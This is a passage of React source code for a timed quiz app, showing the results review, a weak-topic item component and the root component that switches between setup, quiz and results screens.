              const dc = DIFF_MAP[a.question.diff];
              return (
                <div key={i} style={{
                  background: "#0c1420",
                  border: `1px solid ${a.correct ? "#10b98122" : "#ef444422"}`,
                  borderLeft: `3px solid ${a.correct ? "#10b981" : "#ef4444"}`,
                  borderRadius: 10, padding: "12px 14px", marginBottom: 10,
                }}>
                  <div style={{ display: "flex", justifyContent: "space-between", gap: 8, marginBottom: 6 }}>
                    <div style={{ fontSize: 12, color: "#dde6f0", fontWeight: 600, flex: 1, lineHeight: 1.55 }}>
                      Q{i + 1}. {a.question.q.replace("SCENARIO: ", "[S] ")}
                    </div>
                    <span style={{ fontSize: 18, flexShrink: 0 }}>{a.correct ? "✅" : "❌"}</span>
                  </div>
                  <div style={{ display: "flex", gap: 5, flexWrap: "wrap", marginBottom: 6 }}>
                    <Tag color={cc?.color || "#64748b"}>{cc?.icon} {cc?.label}</Tag>
                    <Tag color={dc?.color || "#64748b"}>{dc?.label}</Tag>
                    {a.timedOut && <Tag color="#f59e0b">⏱ Timed Out</Tag>}
                    {a.question.q.startsWith("SCENARIO:") && <Tag color="#f59e0b">🎭 Scenario</Tag>}
                  </div>
                  {!a.correct && (
                    <div style={{ fontSize: 11, marginBottom: 4 }}>
                      {a.selected !== null && <><span style={{ color: "#64748b" }}>Your answer: </span><span style={{ color: "#f87171" }}>{a.question.opts[a.selected]}</span> &nbsp;</>}
                      <span style={{ color: "#64748b" }}>Correct: </span><span style={{ color: "#86efac" }}>{a.question.opts[a.question.ans]}</span>
                    </div>
                  )}
                  <div style={{ fontSize: 11, color: "#475569", lineHeight: 1.6 }}>💡 {a.question.exp}</div>
                </div>
              );
            })}
          </div>
        )}

        {/* Actions */}
        <div style={{ display: "flex", gap: 10, marginTop: 24 }}>
          <button onClick={onHome} style={{
            flex: 1, padding: "14px", borderRadius: 12, border: "1px solid #1a2540",
            background: "#0c1420", color: "#64748b", fontSize: 13, fontWeight: 700, cursor: "pointer",
          }}>⚙️ Change Settings</button>
          <button onClick={onRetry} style={{
            flex: 1, padding: "14px", borderRadius: 12, border: "none", cursor: "pointer",
            background: "linear-gradient(135deg, #00d4ff, #a78bfa)",
            color: "#fff", fontSize: 13, fontWeight: 700,
            boxShadow: "0 0 24px #00d4ff30",
          }}>🔄 Retry Quiz</button>
        </div>
      </div>
    </div>
  );
}
function WeakItem({ label }) {
  return (
    <div style={{ display: "flex", gap: 8, alignItems: "center", padding: "6px 0", borderBottom: "1px solid #141f30" }}>
      <span style={{ color: "#ef4444", fontSize: 13 }}>⚠️</span>
      <span style={{ fontSize: 13, color: "#e2e8f0" }}>{label}</span>
      <span style={{ fontSize: 11, color: "#334155" }}>— below 60%</span>
    </div>
  );
}

/* ─── APP ROOT ───────────────────────────────────────────────── */
export default function App() {
  const [screen, setScreen] = useState("setup");
  const [config, setConfig] = useState(null);
  const [session, setSession] = useState(null);
  const [answers, setAnswers] = useState([]);
  const [finalStreak, setFinalStreak] = useState(0);
  const [stats, setStats] = useState({ sessions: 0, best: 0, total: 0 });

  const start = (cat, diff, count) => {
    const qs = buildSession(cat, diff, count);
    const timerSeconds = DIFF_MAP[diff]?.time || 35;
    setConfig({ cat, diff, count });
    setSession({ questions: qs, timerSeconds });
    setAnswers([]);
    setScreen("quiz");
  };

  const finish = (ans, streak) => {
    setAnswers(ans);
    setFinalStreak(streak);
    const pct = Math.round((ans.filter(a => a.correct).length / ans.length) * 100);
    setStats(s => ({ sessions: s.sessions + 1, best: Math.max(s.best, pct), total: s.total + ans.length }));
    setScreen("results");
  };

  const retry = () => {
    const qs = buildSession(config.cat, config.diff, config.count);
    const timerSeconds = DIFF_MAP[config.diff]?.time || 35;
    setSession({ questions: qs, timerSeconds });
    setAnswers([]);
    setScreen("quiz");
  };

  return (
    <>
      {screen === "setup"   && <SetupScreen onStart={start} totalStats={stats} />}
      {screen === "quiz"    && <QuizScreen session={session} onFinish={finish} />}
      {screen === "results" && <ResultsScreen answers={answers} finalStreak={finalStreak} onRetry={retry} onHome={() => setScreen("setup")} />}
    </>
  );
}
